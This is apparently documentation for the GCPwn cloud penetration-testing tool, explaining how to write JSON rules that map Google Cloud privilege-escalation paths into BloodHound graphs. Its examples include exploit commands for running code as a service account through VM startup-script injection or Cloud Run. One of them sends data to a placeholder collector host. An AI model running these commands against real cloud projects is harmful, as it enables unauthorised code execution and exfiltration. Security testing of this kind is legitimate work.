# OpenGraph - Add Your Own Content

Use this page to add custom privilege-escalation or resource-access rules to GCPwn's OpenGraph pipeline.

## Table of Contents

- [Files You Edit](#user-content-files-you-edit)
- [Rule File Format](#user-content-rule-file-format)
- [Add Necessary Permission Mapping](#user-content-add-necessary-permission-mapping)
- [Single-Permission Rule](#user-content-single-permission-rule)
- [Combo Rule (multi-permission + actAs)](#user-content-combo-rule-multi-permission--actas)
- [Resource Scope Tokens](#user-content-resource-scope-tokens)
- [Validation Workflow](#user-content-validation-workflow)

## Files You Edit

| File | Purpose |
| --- | --- |
| `gcpwn/mappings/og_defined_edges.json` | Rule definitions (add rules under a **category → subcategory** key) |
| `gcpwn/mappings/og_permission_to_roles_map.json` | Permission-to-role map — must include every permission your rules use |

If a required permission is missing from `og_permission_to_roles_map.json`, the rule is silently skipped.

## Rule File Format

`og_defined_edges.json` has a `_schema` key (documentation only) plus category keys. **Each category uses a three-level structure: `category → subcategory → rule_name`.** The subcategory groups rules by the GCP service they target (e.g. `iam`, `compute`, `gke`).

```json
{
  "_schema": { ... },
  "priv_escalation": {
    "iam": { "CAN_IMPERSONATE_SA": { ... }, "CAN_CREATE_SA_ACCESS_TOKEN": { ... } },
    "compute": { "RESET_COMPUTE_STARTUP_SA": { ... }, ... },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "sensitive_resource_access": {
    "secretmanager": { "CAN_READ_SECRET_DATA": { ... } },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "storage_read_access": { ... },
  "collapsed_role_edges": { ... }
}
```

> **Important:** rules must be added under a subcategory object inside the category — not directly under the category key. A rule placed directly under `priv_escalation` (without a subcategory) will be silently ignored by the pipeline.

Add your rules under `priv_escalation` (SA identity assumption, IAM modification, code-execution paths) or `sensitive_resource_access` (data-read paths such as secrets). The pipeline loads both `priv_escalation` and `sensitive_resource_access` by default; use `--edge-categories priv_escalation,sensitive_resource_access,storage_read_access` or `--edge-categories all` to include `storage_read_access` too.

There are two rule shapes: **single-permission** and **combo**.

## Add Necessary Permission Mapping

Before adding a rule, make sure every permission in that rule exists in `og_permission_to_roles_map.json`. If it's missing, generate the mapping:

1. Add missing permissions (one per line) to `scripts/build_predfined_perm_to_role_input.txt`.

2. Run the helper script (needs an authenticated `gcloud` session):

```bash
./scripts/build_predefined_perm_to_roles.sh scripts/build_predfined_perm_to_role_input.txt > perm_to_role_mappings.json
```

3. Merge the new keys into `og_permission_to_roles_map.json`.

## Single-Permission Rule

A single-permission rule fires when one permission is found on a binding in scope. The edge goes directly from the IAM binding node to the target resource node.

**Fields:**

| Field | Required | Purpose |
| --- | --- | --- |
| `permissions` | Yes | List with the triggering permission |
| `on` | Yes | Resource scope token this rule fires against (e.g. `project`, `kmscryptokey`) |
| `description` | Recommended | Human-readable edge description |
| `example_command` | Recommended | Example exploit command (shown in edge properties) |
| `include_all_only` | Optional | `true` = only emit this edge when `--include-all` is passed |

**Example:**

```json
"CAN_DISABLE_KMS_KEY": {
  "permissions": ["cloudkms.cryptoKeys.update"],
  "on": "kmscryptokey",
  "description": "Update KMS key configuration — can disable, enable, or rotate a key.",
  "example_command": "gcloud kms keys update {target_resource} --primary-version {version} --project {project_id}"
}
```

How it works: if any discovered binding grants `cloudkms.cryptoKeys.update` at `kmscryptokey` scope (or at a broader scope that inherits down with `--expand-inherited`), OpenGraph emits a `CAN_DISABLE_KMS_KEY` edge from that binding node to each matching `kmscryptokey` resource node.

## Combo Rule (multi-permission + actAs)

A combo rule fires when a principal holds **two** things simultaneously: a triggering permission AND `iam.serviceAccounts.actAs` on a target service account. The final edge lands on the target SA (not on the intermediate resource).

**Fields:**

| Field | Required | Purpose |
| --- | --- | --- |
| `requires` | Yes | List of permission groups the principal must hold. Each entry: `{permissions: [...], on: "scope-token", status_in: ["STATUS"]}`. `on` and `status_in` are optional. |
| `edge` | Yes | The final edge type emitted (matches the rule's key name) |
| `via` | Yes | `"capability"` — no existing resource required (e.g. create a new Cloud Run service); `"resource"` — matching resource must already exist (e.g. reset a running VM) |
| `act_as` | Yes | The actAs check: always `{"permissions": ["iam.serviceAccounts.actAs"], "on": "service-account"}` |
| `capability_resource_type` | Required when `via=capability` | Intermediate capability node type (e.g. `cloudrunservice`) |
| `description` | Recommended | Human-readable description |
| `example_command` | Recommended | Example exploit command |

**Capability example** (`via: "capability"` — no existing resource needed):

```json
"CREATE_CLOUDRUN_SERVICE_AS_SA": {
  "requires": [
    {
      "permissions": ["run.services.create"],
      "on": "cloudrunservice"
    }
  ],
  "edge": "CREATE_CLOUDRUN_SERVICE_AS_SA",
  "via": "capability",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Deploy a Cloud Run service bound to the target SA and invoke it to execute arbitrary code.",
  "example_command": "modules exploit_cloudrun_service_as_sa --project-id {project_id} --target-sa {target_sa} --exfil-mode logs --invoke --cleanup",
  "capability_resource_type": "cloudrunservice"
}
```

Path shape:
```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → CREATE_CLOUDRUN_SERVICE_AS_SA → GCPIamCapability:cloudrunservice@project:X → CREATE_CLOUDRUN_SERVICE_AS_SA → service-account:target@project.iam.gserviceaccount.com
```

**Resource example** (`via: "resource"` — matching resource must already exist):

```json
"RESET_COMPUTE_STARTUP_SA": {
  "requires": [
    {
      "permissions": ["compute.instances.get", "compute.instances.setMetadata", "compute.instances.reset"],
      "on": "computeinstance",
      "status_in": ["RUNNING"]
    }
  ],
  "edge": "RESET_COMPUTE_STARTUP_SA",
  "via": "resource",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Inject a startup script into a RUNNING VM's metadata, then reset it — executes code as the attached SA.",
  "example_command": "modules exploit_compute_instance_as_sa --project-id {project_id} --instance-name {target_resource} --exfil-url https://BURP_COLLAB --mode startup-script"
}
```

Path shape (lands on the running VM, then on the SA):
```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → RESET_COMPUTE_STARTUP_SA → computeinstance:vm-X → RESET_COMPUTE_STARTUP_SA → service-account:target@project.iam.gserviceaccount.com
```

## Resource Scope Tokens

Use these in `on` (single-permission rules and `requires` entries):

| Token | Resource type |
| --- | --- |
| `org` | Organization |
| `folder` | Folder |
| `project` | Project |
| `computeinstance` | Compute Engine VM |
| `bucket` | Cloud Storage bucket |
| `cloudfunction` | Cloud Function |
| `service-account` | IAM service account |
| `secrets` | Secret Manager secret |
| `kmskeyring` | KMS key ring |
| `kmscryptokey` | KMS crypto key |
| `cloudrunservice` | Cloud Run service |
| `cloudrunjob` | Cloud Run job |
| `artifactregistryrepo` | Artifact Registry repository |
| `pubsubtopic` | Pub/Sub topic |
| `pubsubsubscription` | Pub/Sub subscription |
| `cloudsqlinstance` | Cloud SQL instance |
| `bigquerydataset` | BigQuery dataset |
| `bigquerytable` | BigQuery table |
| `spannerinstance` | Cloud Spanner instance |
| `spannerdatabase` | Cloud Spanner database |
| `cloudtasksqueue` | Cloud Tasks queue |

## Validation Workflow

1. Add your rule under the appropriate **subcategory** inside the category in `og_defined_edges.json` (e.g. `priv_escalation → yourservice → RULE_NAME`). Creating a new subcategory key is fine; the pipeline picks up any subcategory under the category.
2. Ensure every permission in the rule exists in `og_permission_to_roles_map.json`.
3. Rebuild OpenGraph:

```bash
modules run process_og_gcpwn_data --expand-inherited --reset --out Bloodhound_Output
```

4. Import into BloodHound CE and verify:
   - Edge kind exists and has the right name.
   - Path shape matches the intended rule pattern.
   - Scope and status filters work as expected (test with a known binding).
